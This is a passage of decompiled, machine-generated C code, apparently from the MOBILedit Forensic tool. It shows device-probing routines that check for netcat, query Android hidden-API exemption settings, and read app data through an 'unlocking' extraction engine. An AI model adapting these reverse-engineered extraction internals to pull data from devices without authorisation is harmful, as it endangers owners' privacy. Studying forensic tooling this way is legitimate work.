            if ((pQVar17 != (QMapNodeBase *)0x0) && (*(int *)(pQVar17 + 0x18) <= iVar8)) {
              QString::operator=((QString *)(pQVar17 + 0x20),(QString *)&local_e8);
              goto LAB_1403bec83;
            }
          }
          pppuVar19 = (undefined ***)CONCAT71((int7)((ulonglong)pppuVar19 >> 8),bVar6);
          FUN_1403bc5b0(pQVar5,(undefined4 *)&local_res18,(QString *)&local_e8,
                        (QMapNodeBase *)pQVar10,bVar6);
        }
LAB_1403bec83:
        QString::~QString((QString *)&local_e8);
      }
LAB_1403bec8f:
      QString::~QString(local_e0);
      QRegularExpressionMatch::~QRegularExpressionMatch(local_d0);
      bVar6 = QRegularExpressionMatchIterator::hasNext(local_d8);
    } while (bVar6);
  }
  local_res18 = QString::fromAscii_helper("netcat --help",0xd);
  pQVar9 = FUN_1403c0340(param_1,local_res20,(QString *)&local_res18);
  local_res8 = QString::fromAscii_helper("usage",5);
  iVar8 = QString::indexOf(pQVar9,(QString *)&local_res8,0,1);
  *(bool *)(param_1 + 6) = iVar8 != -1;
  QString::~QString((QString *)&local_res8);
  QString::~QString(local_res20);
  QString::~QString((QString *)&local_res18);
  QRegularExpressionMatchIterator::~QRegularExpressionMatchIterator(local_d8);
  QRegularExpression::~QRegularExpression(local_a0);
  QString::~QString(local_98);
  plVar4 = (longlong *)local_res10[1];
  if (plVar4 != (longlong *)0x0) {
    LOCK();
    plVar2 = plVar4 + 1;
    lVar13 = *plVar2;
    *(int *)plVar2 = (int)*plVar2 + -1;
    UNLOCK();
    if ((int)lVar13 == 1) {
      (**(code **)*plVar4)(plVar4);
      LOCK();
      piVar1 = (int *)((longlong)plVar4 + 0xc);
      iVar8 = *piVar1;
      *piVar1 = *piVar1 + -1;
      UNLOCK();
      if (iVar8 == 1) {
        (**(code **)(*plVar4 + 8))(plVar4);
      }
    }
  }
  return;
}


/* [VA: 0x1403bedb0 | MOBILeditForensic.exe.c:605149] */
undefined8 FUN_1403bedb0(longlong *param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4)

{
  uint *puVar1;
  longlong *plVar2;
  int iVar3;
  bool bVar4;
  uint uVar5;
  uint uVar6;
  int iVar7;
  longlong lVar8;
  QVariant *pQVar9;
  int *piVar10;
  QObject *pQVar11;
  longlong *plVar12;
  undefined8 uVar13;
  undefined **ppuVar14;
  undefined8 *puVar15;
  int iVar16;
  int iVar17;
  QObject **ppQVar18;
  QObject *local_res10;
  undefined4 local_res18 [2];
  undefined *local_68;
  longlong lStack_60;
  int local_58 [4];
  undefined8 local_48;
  longlong *local_40;
  
  local_58[0] = 0;
  local_58[1] = 0;
  local_58[2] = 0;
  local_58[3] = 0;
  if (param_1[1] != 0) {
    LOCK();
    piVar10 = (int *)(param_1[1] + 8);
    *piVar10 = *piVar10 + 1;
    UNLOCK();
  }
  local_68 = (undefined *)*param_1;
  lStack_60 = param_1[1];
  piVar10 = local_58;
  FUN_140ba7e20((longlong *)&local_68,piVar10,param_3,param_4);
  lVar8 = FUN_140111d50(param_1,piVar10,param_3,param_4);
  local_res18[0] = 0x56;
  ppQVar18 = (QObject **)local_res18;
  ppuVar14 = &local_68;
  pQVar9 = (QVariant *)FUN_140bbcf00(lVar8,ppuVar14);
  uVar5 = FUN_14012b6d0();
  uVar6 = QVariant::userType(pQVar9);
  pQVar11 = (QObject *)0x0;
  if (uVar5 == uVar6) {
    piVar10 = QVariant::constData(pQVar9);
    iVar17 = *piVar10;
  }
  else {
    local_res10 = (QObject *)((ulonglong)local_res10 & 0xffffffff00000000);
    ppQVar18 = &local_res10;
    ppuVar14 = (undefined **)(ulonglong)uVar5;
    bVar4 = QVariant::convert(pQVar9,uVar5,ppQVar18);
    iVar17 = 0;
    if (bVar4) {
      iVar17 = (int)local_res10;
    }
  }
  QVariant::~QVariant((QVariant *)&local_68);
  lVar8 = FUN_140111d50(param_1,ppuVar14,ppQVar18,param_4);
  local_res18[0] = 0x32;
  ppQVar18 = (QObject **)local_res18;
  ppuVar14 = &local_68;
  pQVar9 = (QVariant *)FUN_140bbcf00(lVar8,ppuVar14);
  uVar5 = FUN_1401079c0();
  uVar6 = QVariant::userType(pQVar9);
  if (uVar5 == uVar6) {
    piVar10 = QVariant::constData(pQVar9);
    iVar16 = *piVar10;
  }
  else {
    local_res10 = (QObject *)((ulonglong)local_res10 & 0xffffffff00000000);
    ppQVar18 = &local_res10;
    ppuVar14 = (undefined **)(ulonglong)uVar5;
    bVar4 = QVariant::convert(pQVar9,uVar5,ppQVar18);
    iVar16 = 0;
    if (bVar4) {
      iVar16 = (int)local_res10;
    }
  }
  QVariant::~QVariant((QVariant *)&local_68);
  if (param_1[1] != 0) {
    LOCK();
    piVar10 = (int *)(param_1[1] + 8);
    *piVar10 = *piVar10 + 1;
    UNLOCK();
  }
  local_68 = (undefined *)*param_1;
  lStack_60 = param_1[1];
  iVar7 = FUN_140cadb90((longlong *)&local_68,ppuVar14,ppQVar18,param_4);
  if (DAT_143664ae0 == (QObject *)0x0) {
    local_68 = &DAT_143664b50;
    lStack_60 = CONCAT71(lStack_60._1_7_,1);
    EnterCriticalSection((LPCRITICAL_SECTION)&DAT_143664b50);
    if (DAT_143664ae0 == (QObject *)0x0) {
      local_res10 = (QObject *)FUN_140e361a4(0x20);
      if (local_res10 != (QObject *)0x0) {
        pQVar11 = FUN_140537740(local_res10);
      }
      DAT_143664b78 = 1;
      DAT_143664ae0 = pQVar11;
    }
    LeaveCriticalSection((LPCRITICAL_SECTION)&DAT_143664b50);
  }
  plVar12 = FUN_14053c880((longlong)DAT_143664ae0,&local_48);
  puVar15 = (undefined8 *)&DAT_00000016;
  uVar13 = FUN_140541250(plVar12,0x16);
  if (local_40 != (longlong *)0x0) {
    LOCK();
    puVar1 = (uint *)(local_40 + 1);
    uVar5 = *puVar1;
    puVar15 = (undefined8 *)(ulonglong)uVar5;
    *puVar1 = *puVar1 - 1;
    UNLOCK();
    if (uVar5 == 1) {
      puVar15 = (undefined8 *)*local_40;
      (*(code *)*puVar15)(local_40);
      LOCK();
      piVar10 = (int *)((longlong)local_40 + 0xc);
      iVar3 = *piVar10;
      *piVar10 = *piVar10 + -1;
      UNLOCK();
      if (iVar3 == 1) {
        (**(code **)(*local_40 + 8))(local_40);
      }
    }
  }
  if (((local_58[0] - 9U < 6) && (iVar17 == 0)) && (iVar16 == 7)) {
    lVar8 = FUN_140111d50(param_1,puVar15,ppQVar18,param_4);
    bVar4 = FUN_1401e7650(lVar8);
    if (((bVar4) && ((iVar7 - 1U & 0xfffffffb) == 0)) && ((char)uVar13 != '\0')) {
      uVar13 = 1;
      goto LAB_1403bf002;
    }
  }
  uVar13 = 0;
LAB_1403bf002:
  plVar12 = (longlong *)param_1[1];
  if (plVar12 != (longlong *)0x0) {
    LOCK();
    plVar2 = plVar12 + 1;
    lVar8 = *plVar2;
    *(int *)plVar2 = (int)*plVar2 + -1;
    UNLOCK();
    if ((int)lVar8 == 1) {
      (**(code **)*plVar12)(plVar12);
      LOCK();
      piVar10 = (int *)((longlong)plVar12 + 0xc);
      iVar17 = *piVar10;
      *piVar10 = *piVar10 + -1;
      UNLOCK();
      if (iVar17 == 1) {
        (**(code **)(*plVar12 + 8))(plVar12);
      }
    }
  }
  return uVar13;
}


/* [VA: 0x1403bf060 | MOBILeditForensic.exe.c:605317] */
undefined1 FUN_1403bf060(void)

{
  return 0;
}


/* [VA: 0x1403bf070 | MOBILeditForensic.exe.c:605325] */
bool FUN_1403bf070(longlong param_1)

{
  return 0x50 < *(int *)(param_1 + 0x20);
}


/* [VA: 0x1403bf080 | MOBILeditForensic.exe.c:605333] */
ulonglong FUN_1403bf080(longlong *param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4)

{
  int *piVar1;
  uint *puVar2;
  longlong *plVar3;
  uint uVar4;
  int iVar5;
  longlong *plVar6;
  int iVar7;
  ulonglong uVar8;
  longlong lVar9;
  undefined8 *puVar10;
  QTypedArrayData<> *local_res10 [2];
  longlong local_48;
  longlong *plStack_40;
  undefined **local_38 [3];
  QByteArray local_20 [8];
  
  if (param_1[1] != 0) {
    LOCK();
    piVar1 = (int *)(param_1[1] + 8);
    *piVar1 = *piVar1 + 1;
    UNLOCK();
  }
  local_48 = *param_1;
  plStack_40 = (longlong *)param_1[1];
  uVar8 = FUN_1403bedb0(&local_48,param_2,param_3,param_4);
  if ((char)uVar8 == '\0') {
    plVar6 = (longlong *)param_1[1];
    if (plVar6 != (longlong *)0x0) {
      LOCK();
      puVar2 = (uint *)(plVar6 + 1);
      uVar4 = *puVar2;
      uVar8 = (ulonglong)uVar4;
      *puVar2 = *puVar2 - 1;
      UNLOCK();
      if (uVar4 == 1) {
        uVar8 = (**(code **)*plVar6)(plVar6);
        LOCK();
        piVar1 = (int *)((longlong)plVar6 + 0xc);
        iVar7 = *piVar1;
        *piVar1 = *piVar1 + -1;
        UNLOCK();
        if (iVar7 == 1) {
          uVar8 = (**(code **)(*plVar6 + 8))(plVar6);
        }
      }
    }
    return uVar8 & 0xffffffffffffff00;
  }
  FUN_140301020(local_38);
  local_38[0] = qdrvman::CByteArrayOutputStream::vftable;
  QByteArray::QByteArray(local_20);
  lVar9 = FUN_140111d50(param_1,param_2,param_3,param_4);
  local_res10[0] =
       QString::fromAscii_helper("settings get global hidden_api_blacklist_exemptions",0x33);
  puVar10 = FUN_140bba5a0(lVar9,&local_48,0x22,(QString *)local_res10,local_38);
  FUN_1401191c0((longlong *)*puVar10);
  plVar6 = plStack_40;
  if (plStack_40 != (longlong *)0x0) {
    LOCK();
    plVar3 = plStack_40 + 1;
    lVar9 = *plVar3;
    *(int *)plVar3 = (int)*plVar3 + -1;
    UNLOCK();
    if ((int)lVar9 == 1) {
      (**(code **)*plStack_40)(plStack_40);
      LOCK();
      piVar1 = (int *)((longlong)plVar6 + 0xc);
      iVar7 = *piVar1;
      *piVar1 = *piVar1 + -1;
      UNLOCK();
      if (iVar7 == 1) {
        (**(code **)(*plVar6 + 8))(plVar6);
      }
    }
  }
  QByteArray::QByteArray((QByteArray *)local_res10,local_20);
  iVar7 = QByteArray::indexOf((QByteArray *)local_res10,"--runtime-args",0);
  QByteArray::~QByteArray((QByteArray *)local_res10);
  QByteArray::~QByteArray(local_20);
  FUN_140301040(local_38);
  plVar6 = (longlong *)param_1[1];
  if (plVar6 != (longlong *)0x0) {
    LOCK();
    plVar3 = plVar6 + 1;
    lVar9 = *plVar3;
    *(int *)plVar3 = (int)*plVar3 + -1;
    UNLOCK();
    if ((int)lVar9 == 1) {
      (**(code **)*plVar6)(plVar6);
      LOCK();
      piVar1 = (int *)((longlong)plVar6 + 0xc);
      iVar5 = *piVar1;
      *piVar1 = *piVar1 + -1;
      UNLOCK();
      if (iVar5 == 1) {
        (**(code **)(*plVar6 + 8))(plVar6);
      }
    }
  }
  return (ulonglong)(iVar7 != -1);
}


/* [VA: 0x1403bf260 | MOBILeditForensic.exe.c:605440] */
void FUN_1403bf260(longlong param_1,QString *param_2,undefined8 param_3)

{
  longlong *plVar1;
  char cVar2;
  void *pvVar3;
  longlong lVar4;
  longlong *plVar5;
  void *pvVar6;
  longlong *plVar7;
  longlong *local_res20;
  undefined **local_a8;
  undefined4 local_a0;
  void *local_98;
  undefined8 uStack_90;
  longlong local_88;
  void *local_80;
  undefined8 local_78;
  QByteArray local_70 [8];
  undefined1 local_68;
  undefined7 uStack_67;
  undefined8 local_58;
  ulonglong uStack_50;
  undefined8 local_48;
  longlong *local_38;
  undefined8 local_30 [3];
  
  local_a0 = 0xa00000c;
  local_a8 = qdrvman::CInternalClassBase::vftable;
  local_98 = (void *)0x0;
  uStack_90 = 0;
  local_88 = 0;
  local_80 = (void *)0x0;
  local_78 = 0;
  local_80 = (void *)FUN_140e361a4(0x28);
  *(void **)local_80 = local_80;
  *(void **)((longlong)local_80 + 8) = local_80;
  *(void **)((longlong)local_80 + 0x10) = local_80;
  *(undefined2 *)((longlong)local_80 + 0x18) = 0x101;
  QByteArray::QByteArray(local_70);
  local_a8 = `public:_void___cdecl_qunlocking::_anon_D427078B::CAppDataExtractorEngine::readFile(QString_const&___ptr64,COutputStream*___ptr64)___ptr64'
             ::__l2::CClass::vftable;
  QString::toStdString(param_2);
  local_48 = param_3;
  lVar4 = FUN_140399190(*(longlong **)(param_1 + 8));
  plVar5 = *(longlong **)(lVar4 + 0x48);
  local_38 = plVar5;
  if (plVar5 == (longlong *)0x0) {
    plVar5 = FUN_140344f90(&local_res20);
    plVar5 = (longlong *)FUN_140111c70(plVar5);
    plVar7 = (longlong *)0x0;
    if (local_res20 != (longlong *)0x0) {
      LOCK();
      plVar1 = local_res20 + 2;
      lVar4 = *plVar1;
      *(int *)plVar1 = (int)*plVar1 + -1;
      UNLOCK();
      if (((int)lVar4 == 1) && (plVar7 = (longlong *)0x0, local_res20 != (longlong *)0x0)) {
        (**(code **)(*local_res20 + 0x18))(local_res20,1);
      }
    }
  }
  else {
    LOCK();
    *(int *)(plVar5 + 2) = (int)plVar5[2] + 1;
    UNLOCK();
    plVar7 = plVar5;
  }
  plVar5 = FUN_140344b60(plVar5,local_30);
  FUN_140345fc0(plVar5,0,1,(longlong)&local_a8);
  if (plVar7 != (longlong *)0x0) {
    LOCK();
    plVar5 = plVar7 + 2;
    lVar4 = *plVar5;
    *(int *)plVar5 = (int)*plVar5 + -1;
    UNLOCK();
    if ((int)lVar4 == 1) {
      (**(code **)(*plVar7 + 0x18))(plVar7,1);
    }
  }
  if (0xf < uStack_50) {
    pvVar3 = (void *)CONCAT71(uStack_67,local_68);
    pvVar6 = pvVar3;
    if ((0xfff < uStack_50 + 1) &&
       (pvVar6 = *(void **)((longlong)pvVar3 + -8),
       0x1f < (ulonglong)((longlong)pvVar3 + (-8 - (longlong)pvVar6)))) goto LAB_1403bf466;
    thunk_FUN_140e3676c(pvVar6);
  }
  local_58 = 0;
  uStack_50 = 0xf;
  local_68 = 0;
  QByteArray::~QByteArray(local_70);
  cVar2 = *(char *)((longlong)*(longlong **)((longlong)local_80 + 8) + 0x19);
  plVar5 = *(longlong **)((longlong)local_80 + 8);
  while (cVar2 == '\0') {
    FUN_14033e610(&local_80,&local_80,(longlong *)plVar5[2]);
    plVar7 = (longlong *)*plVar5;
    thunk_FUN_140e3676c(plVar5);
    plVar5 = plVar7;
    cVar2 = *(char *)((longlong)plVar7 + 0x19);
  }
  thunk_FUN_140e3676c(local_80);
  if (local_98 != (void *)0x0) {
    pvVar6 = local_98;
    if ((0xfff < (ulonglong)(local_88 - (longlong)local_98)) &&
       (pvVar6 = *(void **)((longlong)local_98 + -8),
       0x1f < (ulonglong)((longlong)local_98 + (-8 - (longlong)pvVar6)))) {
LAB_1403bf466:
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
    thunk_FUN_140e3676c(pvVar6);
  }
  return;
}


/* [VA: 0x1403bf490 | MOBILeditForensic.exe.c:605558] */
ulonglong FUN_1403bf490(longlong param_1,ulong param_2,longlong *param_3,int param_4)

{
  longlong *plVar1;
  int iVar2;
  longlong *plVar3;
  code *pcVar4;
  bool bVar5;
  __int64 _Var6;
  longlong lVar7;
  longlong *plVar8;
  undefined8 *puVar9;
  char *pcVar10;
  undefined8 uVar11;
  ulonglong uVar12;
  QTextStream *pQVar13;
  int iVar14;
  longlong local_80;
  longlong *local_78;
  longlong *local_70;
  undefined8 local_68;
  undefined8 uStack_60;
  undefined8 local_58 [4];
  
  bVar5 = false;
  for (iVar14 = 0; iVar14 < 10; iVar14 = iVar14 + 1) {
    if (bVar5) goto LAB_1403bf653;
    Sleep(500);
    local_68 = 0x8000000000000000;
    uStack_60 = 0x8000000000000000;
    QElapsedTimer::start((QElapsedTimer *)&local_68);
    while (_Var6 = QElapsedTimer::elapsed((QElapsedTimer *)&local_68), _Var6 < param_4) {
      lVar7 = FUN_140399190(*(longlong **)(param_1 + 8));
      plVar3 = *(longlong **)(lVar7 + 0x48);
      local_70 = plVar3;
      if (plVar3 == (longlong *)0x0) {
        plVar8 = FUN_140344f90(&local_78);
        plVar8 = (longlong *)FUN_140111c70(plVar8);
        if (local_78 != (longlong *)0x0) {
          LOCK();
          plVar1 = local_78 + 2;
          lVar7 = *plVar1;
          *(int *)plVar1 = (int)*plVar1 + -1;
          UNLOCK();
          if (((int)lVar7 == 1) && (local_78 != (longlong *)0x0)) {
            (**(code **)(*local_78 + 0x18))(local_78,1);
          }
        }
      }
      else {
        LOCK();
        *(int *)(plVar3 + 2) = (int)plVar3[2] + 1;
        UNLOCK();
        plVar8 = plVar3;
      }
      puVar9 = FUN_140344b60(plVar8,local_58);
      FUN_1403458e0((QByteArray *)&local_80,puVar9,0xa00000b,param_2);
      if (plVar3 != (longlong *)0x0) {
        LOCK();
        plVar8 = plVar3 + 2;
        lVar7 = *plVar8;
        *(int *)plVar8 = (int)*plVar8 + -1;
        UNLOCK();
        if ((int)lVar7 == 1) {
          (**(code **)(*plVar3 + 0x18))(plVar3,1);
        }
      }
      pcVar4 = *(code **)(*param_3 + 8);
      iVar2 = *(int *)(local_80 + 4);
      pcVar10 = QByteArray::data((QByteArray *)&local_80);
      (*pcVar4)(param_3,pcVar10,(longlong)iVar2);
      bVar5 = true;
      QByteArray::~QByteArray((QByteArray *)&local_80);
    }
  }
  if (bVar5) {
LAB_1403bf653:
    uVar11 = (**(code **)(*param_3 + 0x18))(param_3);
    uVar12 = CONCAT71((int7)((ulonglong)uVar11 >> 8),1);
  }
  else {
    lVar7 = FUN_1400e1f80();
    puVar9 = FUN_140565240(lVar7,&local_78,2,
                           "c:\\Build\\Temporary\\ExpressRelease2601\\qme\\src\\qunlocking\\AppDataExtractor.cpp"
                           ,0x22b);
    pQVar13 = QTextStream::operator<<((QTextStream *)*puVar9,"Cannot read from port: ");
    pQVar13 = QTextStream::operator<<(pQVar13,param_2);
    if (local_78 != (longlong *)0x0) {
      pQVar13 = (QTextStream *)(**(code **)*local_78)(local_78,1);
    }
    uVar12 = (ulonglong)pQVar13 & 0xffffffffffffff00;
  }
  return uVar12;
}


/* [VA: 0x1403bf6e0 | MOBILeditForensic.exe.c:605655] */
void FUN_1403bf6e0(undefined8 *param_1,undefined8 param_2,undefined8 param_3,TypeDescriptor *param_4
                  )

{
  FUN_1403bf710((longlong *)*param_1,'\x01',param_3,param_4);
  return;
}


/* [VA: 0x1403bf6f0 | MOBILeditForensic.exe.c:605665] */
void FUN_1403bf6f0(void)

{
  return;
}


/* [VA: 0x1403bf700 | MOBILeditForensic.exe.c:605673] */
void FUN_1403bf700(longlong param_1)

{
  *(undefined4 *)(param_1 + 0x20) = 0;
  return;
}


/* [VA: 0x1403bf710 | MOBILeditForensic.exe.c:605682] */
void FUN_1403bf710(longlong *param_1,char param_2,undefined8 param_3,TypeDescriptor *param_4)

{
  longlong *plVar1;
  int *piVar2;
  uint *puVar3;
  Data *pDVar4;
  undefined **ppuVar5;
  code *pcVar6;
  void *pvVar7;
  undefined **ppuVar8;
  char cVar9;
  bool bVar10;
  int iVar11;
  int iVar12;
  longlong lVar13;
  undefined8 *puVar14;
  QObject *pQVar15;
  void **ppvVar16;
  void **ppvVar17;
  longlong *plVar18;
  longlong *plVar19;
  undefined **ppuVar20;
  QTypedArrayData<> *pQVar21;
  undefined2 *puVar22;
  undefined *puVar23;
  undefined **ppuVar24;
  QString *pQVar25;
  undefined **ppuVar26;
  Data *pDVar27;
  Data *pDVar28;
  TypeDescriptor *pTVar29;
  uint uVar30;
  uint uVar31;
  longlong *local_res18;
  undefined8 local_res20;
  Data *local_198;
  undefined8 local_190;
  undefined **local_188;
  undefined **ppuStack_180;
  longlong *local_178;
  undefined **local_168;
  undefined **ppuStack_160;
  QByteArray local_150 [8];
  longlong *local_148;
  undefined **local_140;
  undefined **local_138;
  QTypedArrayData<> *local_130;
  undefined1 local_128 [16];
  undefined *local_118;
  longlong *local_110;
  longlong *local_108 [2];
  undefined **local_f8;
  undefined1 local_e8 [16];
  undefined **local_d8;
  undefined **ppuStack_d0;
  undefined **local_c8;
  undefined **local_c0;
  longlong local_b8;
  longlong *local_b0;
  QObject *local_a8;
  undefined *local_a0;
  undefined1 local_98;
  undefined8 local_90;
  longlong *local_88;
  QTypedArrayData<> local_80 [8];
  longlong *local_78;
  undefined8 local_70;
  longlong *local_68;
  undefined8 local_60;
  longlong *local_58;
  
  uVar31 = 0;
  local_190 = (undefined **)((ulonglong)local_190 & 0xffffffff00000000);
  if (((longlong *)param_1[0xb] == (longlong *)0x0) ||
     ((cVar9 = (**(code **)(*(longlong *)param_1[0xb] + 0x18))(), cVar9 == '\0' && (param_2 == '\0')
      ))) {
    return;
  }
  (**(code **)(*(longlong *)param_1[0xb] + 0x20))();
  lVar13 = FUN_140399190(param_1);
  plVar18 = *(longlong **)(lVar13 + 0x48);
  local_res20 = plVar18;
  if (plVar18 == (longlong *)0x0) {
    plVar19 = FUN_140344f90(&local_res18);
    plVar19 = (longlong *)FUN_140111c70(plVar19);
    if (local_res18 != (longlong *)0x0) {
      LOCK();
      plVar1 = local_res18 + 2;
      lVar13 = *plVar1;
      *(int *)plVar1 = (int)*plVar1 + -1;
      UNLOCK();
      if (((int)lVar13 == 1) && (local_res18 != (longlong *)0x0)) {
        (**(code **)(*local_res18 + 0x18))();
      }
    }
  }
  else {
    LOCK();
    *(int *)(plVar18 + 2) = (int)plVar18[2] + 1;
    UNLOCK();
    plVar19 = plVar18;
  }
  if (plVar19[0xf] != 0) {
    LOCK();
    piVar2 = (int *)(plVar19[0xf] + 8);
    *piVar2 = *piVar2 + 1;
    UNLOCK();
  }
  local_f8 = (undefined **)plVar19[0xe];
  ppuVar24 = (undefined **)plVar19[0xf];
  local_140 = ppuVar24;
  local_d8 = local_f8;
  ppuStack_d0 = ppuVar24;
  if (plVar18 != (longlong *)0x0) {
    LOCK();
    plVar19 = plVar18 + 2;
    lVar13 = *plVar19;
    *(int *)plVar19 = (int)*plVar19 + -1;
    UNLOCK();
    if ((int)lVar13 == 1) {
      (**(code **)(*plVar18 + 0x18))(plVar18,1);
    }
  }
  lVar13 = FUN_140399190(param_1);
  pTVar29 = (TypeDescriptor *)0x19;
  puVar14 = FUN_140bba310(lVar13,&local_188,0x19);
  FUN_1401191c0((longlong *)*puVar14);
  if (ppuStack_180 != (undefined **)0x0) {
    LOCK();
    plVar18 = (longlong *)(ppuStack_180 + 1);
    lVar13 = *plVar18;
    *(int *)plVar18 = (int)*plVar18 + -1;
    UNLOCK();
    if ((int)lVar13 == 1) {
      (**(code **)*ppuStack_180)(ppuStack_180);
      LOCK();
      piVar2 = (int *)((longlong)ppuStack_180 + 0xc);
      iVar11 = *piVar2;
      *piVar2 = *piVar2 + -1;
      UNLOCK();
      if (iVar11 == 1) {
        (**(code **)((longlong)*ppuStack_180 + 8))(ppuStack_180);
      }
    }
  }
  ppuVar8 = ppuStack_d0;
  ppuVar5 = local_d8;
  pQVar15 = DAT_143665618;
  if (ppuVar24 != (undefined **)0x0) {
    LOCK();
    *(int *)(ppuVar24 + 1) = *(int *)(ppuVar24 + 1) + 1;
    UNLOCK();
  }
  local_188 = local_d8;
  ppuStack_180 = ppuStack_d0;
  FUN_14034f010(pQVar15,(longlong *)&local_188);
  Sleep(5000);
  pQVar15 = DAT_143665618;
  if (ppuVar24 != (undefined **)0x0) {
    LOCK();
    *(int *)(ppuVar24 + 1) = *(int *)(ppuVar24 + 1) + 1;
    UNLOCK();
  }
  local_188 = ppuVar5;
  ppuStack_180 = ppuVar8;
  FUN_14034f350(pQVar15,(longlong *)&local_188);
  (**(code **)(*(longlong *)param_1[0xb] + 0x28))();
  ppuVar26 = local_138;
LAB_1403bf8e9:
  if (((longlong *)param_1[9] != (longlong *)0x0) &&
     (cVar9 = (**(code **)(*(longlong *)param_1[9] + 0x10))(), cVar9 != '\0')) {
    if (ppuVar24 == (undefined **)0x0) {
      return;
    }
    LOCK();
    ppuVar5 = ppuVar24 + 1;
    iVar11 = *(int *)ppuVar5;
    *(int *)ppuVar5 = *(int *)ppuVar5 + -1;
    UNLOCK();
    if (iVar11 != 1) {
      return;
    }
    (**(code **)*ppuVar24)(ppuVar24);
    LOCK();
    piVar2 = (int *)((longlong)ppuVar24 + 0xc);
    iVar11 = *piVar2;
    *piVar2 = *piVar2 + -1;
    UNLOCK();
    if (iVar11 != 1) {
      return;
    }
    puVar23 = *ppuVar24;
LAB_1403c0220:
    (**(code **)(puVar23 + 8))(ppuVar24);
    return;
  }
  Sleep(1000);
  if (DAT_143664af0 == (QObject *)0x0) {
    local_a0 = &DAT_143664bb8;
    local_98 = 1;
    EnterCriticalSection((LPCRITICAL_SECTION)&DAT_143664bb8);
    if (DAT_143664af0 == (QObject *)0x0) {
      local_a8 = (QObject *)FUN_140e361a4(0x50);
      pQVar15 = (QObject *)0x0;
      if (local_a8 != (QObject *)0x0) {
        pQVar15 = FUN_140be4020(local_a8);
      }
      DAT_143664be0 = 1;
      DAT_143664af0 = pQVar15;
    }
    LeaveCriticalSection((LPCRITICAL_SECTION)&DAT_143664bb8);
  }
  pQVar25 = (QString *)(DAT_143664af0 + 0x28);
  FUN_1401e7830((QListData *)&local_198,(QListData *)pQVar25);
  local_res20 = (longlong *)(CONCAT44(local_res20._4_4_,uVar31) | 8);
  if (1 < *(uint *)local_198) {
    pQVar25 = (QString *)(ulonglong)*(uint *)(local_198 + 4);
    FUN_1401ec040((QListData *)&local_198,*(uint *)(local_198 + 4));
  }
  ppvVar16 = QListData::begin((QListData *)&local_198);
  if (1 < *(uint *)local_198) {
    pQVar25 = (QString *)(ulonglong)*(uint *)(local_198 + 4);
    FUN_1401ec040((QListData *)&local_198,*(uint *)(local_198 + 4));
  }
  ppvVar17 = QListData::end((QListData *)&local_198);
  uVar31 = uVar31 | 8;
  for (; ppvVar16 != ppvVar17; ppvVar16 = ppvVar16 + 1) {
    plVar18 = *ppvVar16;
    if (plVar18[1] != 0) {
      LOCK();
      piVar2 = (int *)(plVar18[1] + 8);
      *piVar2 = *piVar2 + 1;
      UNLOCK();
    }
    local_138 = (undefined **)*plVar18;
    local_190 = (undefined **)plVar18[1];
    if (plVar18[3] != 0) {
      LOCK();
      piVar2 = (int *)(plVar18[3] + 8);
      *piVar2 = *piVar2 + 1;
      UNLOCK();
    }
    local_b8 = plVar18[2];
    local_148 = (longlong *)plVar18[3];
    local_178 = (longlong *)0x0;
    local_c8 = local_138;
    local_c0 = local_190;
    local_b0 = local_148;
    plVar18 = FUN_140bbc000(&local_90,pQVar25,pTVar29,param_4);
    plVar19 = (longlong *)FUN_140111d50((longlong *)&local_c8,pQVar25,pTVar29,param_4);
    pcVar6 = *(code **)(*plVar19 + 0x248);
    pQVar25 = (QString *)FUN_140111d50(plVar18,pQVar25,pTVar29,param_4);
    cVar9 = (*pcVar6)(plVar19);
    plVar18 = local_88;
    if (local_88 != (longlong *)0x0) {
      LOCK();
      puVar3 = (uint *)(local_88 + 1);
      uVar31 = *puVar3;
      pQVar25 = (QString *)(ulonglong)uVar31;
      *puVar3 = *puVar3 - 1;
      UNLOCK();
      if (uVar31 == 1) {
        pQVar25 = (QString *)*local_88;
        (**(code **)pQVar25)(local_88);
        LOCK();
        piVar2 = (int *)((longlong)plVar18 + 0xc);
        iVar11 = *piVar2;
        *piVar2 = *piVar2 + -1;
        UNLOCK();
        if (iVar11 == 1) {
          (**(code **)(*plVar18 + 8))(plVar18);
        }
      }
    }
    ppuVar24 = local_190;
    uVar31 = (uint)local_res20;
    uVar30 = (uint)local_res20;
    if (cVar9 == '\0') {
LAB_1403bfc3f:
      bVar10 = false;
    }
    else {
      if (local_190 != (undefined **)0x0) {
        LOCK();
        *(int *)(local_190 + 1) = *(int *)(local_190 + 1) + 1;
        UNLOCK();
      }
      local_188 = local_138;
      ppuStack_180 = local_190;
      uVar30 = (uint)local_res20 | 1;
      local_res20 = (longlong *)((ulonglong)local_res20 | 1);
      local_190 = (undefined **)(CONCAT44(local_190._4_4_,uVar31) | 1);
      lVar13 = FUN_140111d50((longlong *)&local_188,pQVar25,pTVar29,param_4);
      param_4 = &qsources::CDeviceSource::RTTI_Type_Descriptor;
      pTVar29 = &qsources::CSource::RTTI_Type_Descriptor;
      pQVar25 = (QString *)0x0;
      local_178 = (longlong *)__RTDynamicCast(lVar13);
      if (local_178 == (longlong *)0x0) goto LAB_1403bfc3f;
      ppuVar26 = (undefined **)local_178[9];
      if (ppuVar26 != (undefined **)0x0) {
        LOCK();
        *(int *)(ppuVar26 + 2) = *(int *)(ppuVar26 + 2) + 1;
        UNLOCK();
      }
      local_190 = (undefined **)(CONCAT44(local_190._4_4_,uVar31) | 3);
      ppuVar20 = ppuVar26;
      local_138 = ppuVar26;
      if (ppuVar26 == (undefined **)0x0) {
        plVar18 = FUN_140344f90(local_108);
        ppuVar20 = (undefined **)FUN_140111c70(plVar18);
        if (local_108[0] != (longlong *)0x0) {
          LOCK();
          plVar18 = local_108[0] + 2;
          lVar13 = *plVar18;
          *(int *)plVar18 = (int)*plVar18 + -1;
          UNLOCK();
          if (((int)lVar13 == 1) && (local_108[0] != (longlong *)0x0)) {
            (**(code **)(*local_108[0] + 0x18))();
          }
        }
      }
      if (ppuVar20[0xf] != (undefined *)0x0) {
        LOCK();
        piVar2 = (int *)(ppuVar20[0xf] + 8);
        *piVar2 = *piVar2 + 1;
        UNLOCK();
      }
      local_118 = ppuVar20[0xe];
      local_110 = (longlong *)ppuVar20[0xf];
      uVar30 = uVar31 | 7;
      local_res20 = (longlong *)(CONCAT44(local_res20._4_4_,uVar31) | 7);
      local_190 = (undefined **)(CONCAT44(local_190._4_4_,uVar31) | 7);
      local_168 = (undefined **)FUN_14017afb0((longlong *)&local_118);
      ppuVar20 = local_f8;
      if (local_f8 == (undefined **)0x0) {
